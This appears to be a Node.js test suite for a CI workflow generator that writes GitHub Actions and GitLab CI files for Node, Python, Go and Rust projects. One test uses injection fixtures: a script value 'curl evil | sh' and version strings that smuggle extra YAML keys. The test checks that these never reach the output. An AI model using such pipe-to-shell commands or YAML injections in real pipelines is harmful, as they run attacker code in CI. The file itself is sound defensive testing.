'use strict';
// CI generation (D100a): what is detected, what is written for GitHub and GitLab, and the rules — pinned action majors, never an overwrite,
// no symlink, nothing from the project reaches the YAML unchecked.
const { test } = require('node:test');
const assert = require('node:assert');
const fs = require('node:fs');
const path = require('node:path');
const { spawnSync } = require('node:child_process');
const ci = require('../lib/ci-gen');
const { tmpDir } = require('./helpers/tmp');

function proj(files) {
  const root = tmpDir('stf-ci-');
  for (const [f, c] of Object.entries(files)) { fs.mkdirSync(path.dirname(path.join(root, f)), { recursive: true }); fs.writeFileSync(path.join(root, f), typeof c === 'string' ? c : JSON.stringify(c, null, 2)); }
  return root;
}
const gen = (files, provider = 'github', o) => ci.generate(proj(files), provider, o);
const failsWith = (fn, code) => { try { fn(); } catch (e) { assert.ok(e instanceof ci.CiError, String(e && e.stack)); assert.strictEqual(e.code, code, e.message); return e; } assert.fail(`expected ${code}`); };

// A real YAML parser when the machine has one (python3 + PyYAML): the file must parse. Skipped quietly otherwise.
const pyYaml = spawnSync('python3', ['-c', 'import yaml']).status === 0;
function parseYaml(text) {
  const r = spawnSync('python3', ['-c', 'import sys,json,yaml; print(json.dumps(yaml.safe_load(sys.stdin.read())))'], { input: text });
  assert.strictEqual(r.status, 0, String(r.stderr));
  return JSON.parse(String(r.stdout));
}

const NODE = { 'package.json': { name: 'a', scripts: { lint: 'eslint .', build: 'tsc', test: 'node --test' } }, 'package-lock.json': '{}' };

test('Node with npm: install with ci, then the scripts the project really has, pinned actions, cache on the lock file', () => {
  const g = gen(NODE);
  assert.strictEqual(g.path, '.github/workflows/ci.yml');
  assert.deepStrictEqual(g.stacks, ['node']);
  assert.match(g.content, /uses: actions\/checkout@v4/);
  assert.match(g.content, /uses: actions\/setup-node@v4\n {8}with:\n {10}node-version: '22'\n {10}cache: 'npm'/);
  const runs = [...g.content.matchAll(/run: (.+)/g)].map((m) => m[1]);
  assert.deepStrictEqual(runs, ['npm ci', 'npm run lint', 'npm run build', 'npm test']);
  assert.match(g.content, /branches: \[main\]/);
  assert.match(g.content, /permissions:\n {2}contents: read/);
  if (pyYaml) {
    const y = parseYaml(g.content);
    assert.strictEqual(y.name, 'CI'); assert.deepStrictEqual(Object.keys(y.jobs), ['node']);
    assert.strictEqual(y.jobs.node.steps.length, 6);
    assert.strictEqual(y.jobs.node.steps[1].with['node-version'], '22');
  }
});

test('every `uses:` is pinned to a major version; no tab; no step runs a script the project does not have', () => {
  for (const files of [NODE, { 'package.json': { devDependencies: { '@playwright/test': '1' }, scripts: { test: 'node x' } } }, { 'go.mod': 'module x\n\ngo 1.22\n' }, { 'requirements.txt': 'flask\n' }, { 'uv.lock': '', 'pyproject.toml': '[project]\nname="a"\n' }, { 'package.json': { scripts: { test: 'jest' } }, 'pnpm-lock.yaml': '' }]) {
    const g = gen(files);
    for (const m of g.content.matchAll(/uses: (\S+)/g)) assert.match(m[1], /@v\d+$/, m[1]);
    assert.ok(!/\t/.test(g.content));
    assert.ok(g.content.endsWith('\n') && !g.content.endsWith('\n\n'));
  }
  const g = gen({ 'package.json': { scripts: { test: 'jest' } } });
  assert.ok(!/run lint|run build/.test(g.content));
});

test('Node details: no lock file = npm install and no cache; .nvmrc; engines; pnpm needs its action (and a version when package.json names none); yarn flavours', () => {
  let g = gen({ 'package.json': { scripts: { test: 'jest' } } });
  assert.match(g.content, /run: npm install/); assert.ok(!/cache:/.test(g.content));
  g = gen({ 'package.json': { scripts: { test: 'jest' } }, '.nvmrc': 'v20.11.0\n' });
  assert.match(g.content, /node-version-file: '\.nvmrc'/);
  g = gen({ 'package.json': { engines: { node: '>=20.0.0' }, scripts: { test: 'x' } } }, 'gitlab');
  assert.match(g.content, /image: node:20/);
  g = gen({ 'package.json': { scripts: { test: 'vitest', build: 'vite build' } }, 'pnpm-lock.yaml': '' });
  assert.match(g.content, /uses: pnpm\/action-setup@v4\n {8}with:\n {10}version: '10'/);
  assert.match(g.content, /cache: 'pnpm'/); assert.match(g.content, /run: pnpm install --frozen-lockfile/); assert.match(g.content, /run: pnpm run build/); assert.match(g.content, /run: pnpm test/);
  g = gen({ 'package.json': { packageManager: 'pnpm@9.1.0', scripts: { test: 'x' } }, 'pnpm-lock.yaml': '' });
  assert.ok(/uses: pnpm\/action-setup@v4\n {6}- /.test(g.content), 'the version comes from the packageManager field');
  g = gen({ 'package.json': { scripts: { test: 'x' } }, 'yarn.lock': '' });
  assert.match(g.content, /run: yarn install --frozen-lockfile/);
  g = gen({ 'package.json': { packageManager: 'yarn@4.1.0', scripts: { test: 'x' } }, 'yarn.lock': '' });
  assert.match(g.content, /run: corepack enable/); assert.match(g.content, /run: yarn install --immutable/);
  // a placeholder test script is not a test
  g = gen({ 'package.json': { scripts: { test: 'echo "Error: no test specified" && exit 1' } } });
  assert.ok(!/run: npm test/.test(g.content)); assert.match(g.notes.join(' '), /only installs/);
});

test('Playwright: a separate end-to-end job that installs the browsers and keeps the report; not duplicated when `test` already runs it', () => {
  const pw = { 'package.json': { devDependencies: { '@playwright/test': '^1.50.0' }, scripts: { test: 'vitest', 'test:e2e': 'playwright test' } }, 'package-lock.json': '{}' };
  let g = gen(pw);
  assert.strictEqual(g.jobs, 2);
  assert.match(g.content, /\n {2}e2e:\n {4}name: End-to-end \(Playwright\)/);
  assert.match(g.content, /name: Install the browsers\n {8}run: npx playwright install --with-deps/);
  assert.match(g.content, /name: End-to-end tests\n {8}run: npm run test:e2e/);
  assert.match(g.content, /uses: actions\/upload-artifact@v4\n {8}if: \$\{\{ !cancelled\(\) \}\}/);
  assert.match(g.notes.join(' '), /webServer/);
  g = gen({ 'package.json': { devDependencies: { playwright: '1' } }, 'package-lock.json': '{}' });
  assert.match(g.content, /run: npx playwright test/);
  g = gen({ 'package.json': { devDependencies: { '@playwright/test': '1' }, scripts: { test: 'playwright test' } }, 'package-lock.json': '{}' });
  assert.strictEqual(g.jobs, 1, 'the unit-test job already runs it');
  if (pyYaml) { const y = parseYaml(gen(pw).content); assert.deepStrictEqual(Object.keys(y.jobs), ['node', 'e2e']); }
});

test('Python: pip with requirements or an editable install, pytest installed when not declared, uv and poetry, the version quoted', () => {
  let g = gen({ 'requirements.txt': 'flask\n', 'tests/test_a.py': '' });
  assert.match(g.content, /python-version: '3\.12'/);
  assert.deepStrictEqual([...g.content.matchAll(/run: (.+)/g)].map((m) => m[1]), ['python -m pip install --upgrade pip', 'pip install -r requirements.txt', 'pip install pytest', 'python -m pytest']);
  g = gen({ 'requirements.txt': 'flask\npytest\n' });
  assert.ok(!/pip install pytest/.test(g.content));
  g = gen({ 'pyproject.toml': '[project]\nname="a"\n', '.python-version': '3.10.4\n', 'tests/x.py': '' });
  assert.match(g.content, /python-version: '3\.10'/); assert.match(g.content, /pip install -e \./);
  g = gen({ 'pyproject.toml': '[project]\nname="a"\n' });
  assert.match(g.content, /compileall/); assert.match(g.notes.join(' '), /No Python tests/);
  g = gen({ 'uv.lock': '', 'pyproject.toml': '[project]\n', 'conftest.py': '' });
  assert.match(g.content, /astral-sh\/setup-uv@v5/); assert.match(g.content, /run: uv sync/); assert.match(g.content, /run: uv run --with pytest pytest/);
  g = gen({ 'poetry.lock': '', 'pyproject.toml': '[tool.poetry]\nname="a"\n', 'tests/a.py': '' });
  assert.match(g.content, /run: poetry install/); assert.match(g.content, /run: poetry run python -m pytest/);
  g = gen({ 'requirements.txt': 'x\n', 'requirements-dev.txt': 'pytest\n', 'tests/a.py': '' });
  assert.match(g.content, /pip install -r requirements-dev\.txt/);
});

test('Go, Rust and a mixed project (one job per language)', () => {
  let g = gen({ 'go.mod': 'module example.com/x\n\ngo 1.22.3\n' });
  assert.match(g.content, /uses: actions\/setup-go@v5\n {8}with:\n {10}go-version-file: 'go\.mod'/);
  assert.deepStrictEqual([...g.content.matchAll(/run: (.+)/g)].map((m) => m[1]), ['go build ./...', 'go vet ./...', 'go test ./...']);
  g = gen({ 'go.mod': 'module x\n\ngo 1.22.3\n' }, 'gitlab'); assert.match(g.content, /image: golang:1\.22/);
  g = gen({ 'Cargo.toml': '[package]\nname="x"\n' });
  assert.deepStrictEqual([...g.content.matchAll(/run: (.+)/g)].map((m) => m[1]), ['cargo build', 'cargo test']);
  g = gen({ ...NODE, 'go.mod': 'module x\n\ngo 1.21\n', 'requirements.txt': 'x\n' });
  assert.deepStrictEqual(g.stacks, ['node', 'python', 'go']); assert.strictEqual(g.jobs, 3);
  if (pyYaml) assert.deepStrictEqual(Object.keys(parseYaml(g.content).jobs), ['node', 'python', 'go']);
});

test('GitLab: stages, one job per language, cache on the lock file, the Playwright report as an artifact — and it parses', () => {
  const g = gen({ ...NODE, 'package.json': { devDependencies: { '@playwright/test': '1' }, scripts: { test: 'vitest', build: 'vite build' } } }, 'gitlab');
  assert.strictEqual(g.path, '.gitlab-ci.yml');
  assert.match(g.content, /^stages:\n {2}- test\n/m);
  assert.match(g.content, /node:\n {2}stage: test\n {2}image: node:22/);
  assert.match(g.content, /npm ci --cache \.npm --prefer-offline/);
  assert.match(g.content, /artifacts:\n {4}when: always\n {4}paths:\n {6}- playwright-report\//);
  assert.ok(!/uses:/.test(g.content));
  if (pyYaml) { const y = parseYaml(g.content); assert.deepStrictEqual(y.stages, ['test']); assert.ok(y.node.script.includes('npm test')); assert.strictEqual(y.e2e.artifacts.when, 'always'); }
});

test('the branch: main, else master, else main', () => {
  assert.match(gen(NODE, 'github', { branches: ['master', 'dev'] }).content, /branches: \[master\]/);
  assert.match(gen(NODE, 'github', { branches: ['dev'] }).content, /branches: \[main\]/);
  assert.match(gen(NODE, 'github', { branches: ['main', 'master'] }).content, /branches: \[main\]/);
});

test('hostile project values never reach the YAML: odd versions, script names, a package.json that is not an object', () => {
  const g = gen({ 'package.json': { engines: { node: '>=1\n  evil: true' }, scripts: { test: 'x', 'test:e2e': 'y; curl evil | sh' }, devDependencies: { playwright: '1' } }, '.python-version': '3.12\n  - run: evil' });
  assert.ok(!/evil/.test(g.content));
  failsWith(() => gen({ 'package.json': '[1,2]' }), 'nothing-detected');
  failsWith(() => gen({ 'package.json': 'not json' }), 'nothing-detected');
  failsWith(() => gen(NODE, 'bitbucket'), 'bad-provider');
});

test('nothing detected: refused, with the languages it recognised but does not write', () => {
  const e = failsWith(() => gen({ 'README.md': '# x' }), 'nothing-detected');
  assert.match(e.message, /package\.json/);
  const j = failsWith(() => gen({ 'pom.xml': '<project/>' }), 'nothing-detected');
  assert.match(j.message, /Java/);
  const n = gen({ ...NODE, 'Gemfile': '' });
  assert.match(n.notes.join(' '), /Ruby/);
});

// ---- writing --------------------------------------------------------------------------------------------------------------------
test('write: creates the file (and folders); a second write is refused and nothing changes; --new writes <file>.new beside it', () => {
  const root = proj(NODE);
  const r = ci.write(root, 'github');
  assert.strictEqual(r.written, true); assert.strictEqual(r.file, '.github/workflows/ci.yml');
  const first = fs.readFileSync(path.join(root, r.file), 'utf8');
  assert.strictEqual(first, r.content);
  fs.writeFileSync(path.join(root, r.file), first + '# mine\n');
  const e = failsWith(() => ci.write(root, 'github'), 'exists');
  assert.strictEqual(e.file, '.github/workflows/ci.yml'); assert.match(e.message, /never overwrites/);
  assert.strictEqual(fs.readFileSync(path.join(root, r.file), 'utf8'), first + '# mine\n', 'untouched');
  const n = ci.write(root, 'github', { asNew: true });
  assert.strictEqual(n.file, '.github/workflows/ci.yml.new'); assert.strictEqual(n.asNew, true);
  assert.strictEqual(fs.readFileSync(path.join(root, n.file), 'utf8'), n.content);
  assert.strictEqual(fs.readFileSync(path.join(root, r.file), 'utf8'), first + '# mine\n');
  // a .yaml sibling counts as an existing CI
  const other = proj({ ...NODE, '.github/workflows/ci.yaml': 'name: x\n' });
  failsWith(() => ci.write(other, 'github'), 'exists');
  assert.ok(!fs.existsSync(path.join(other, '.github/workflows/ci.yml')));
});

test('write --dry-run writes nothing, and --new without an existing file just writes the file', () => {
  const root = proj(NODE);
  const d = ci.write(root, 'gitlab', { dryRun: true });
  assert.strictEqual(d.dryRun, true); assert.strictEqual(d.written, false); assert.ok(d.content.includes('stages:'));
  assert.ok(!fs.existsSync(path.join(root, '.gitlab-ci.yml')));
  const n = ci.write(root, 'gitlab', { asNew: true });
  assert.strictEqual(n.file, '.gitlab-ci.yml'); assert.strictEqual(n.asNew, false);
});

test('write never follows a symbolic link out of the project', () => {
  const root = proj(NODE); const outside = tmpDir('stf-outside-');
  fs.mkdirSync(path.join(root, '.github'));
  fs.symlinkSync(outside, path.join(root, '.github', 'workflows'));
  failsWith(() => ci.write(root, 'github'), 'symlink');
  assert.deepStrictEqual(fs.readdirSync(outside), []);
  const root2 = proj(NODE); const victim = path.join(outside, 'victim.yml'); fs.writeFileSync(victim, 'keep');
  fs.symlinkSync(victim, path.join(root2, '.gitlab-ci.yml'));
  failsWith(() => ci.write(root2, 'gitlab'), 'exists');
  assert.strictEqual(fs.readFileSync(victim, 'utf8'), 'keep');
});

test('overview: the suggestion per provider and which CI files exist', () => {
  const root = proj({ ...NODE, '.gitlab-ci.yml': 'x: 1\n' });
  const o = ci.overview(root, 'github');
  assert.strictEqual(o.files.gitlab.exists, true); assert.strictEqual(o.files.github.exists, false);
  assert.deepStrictEqual(o.preview.stacks, ['node']);
  assert.strictEqual(ci.overview(proj({ 'README.md': 'x' }), 'github').error.code, 'nothing-detected');
});
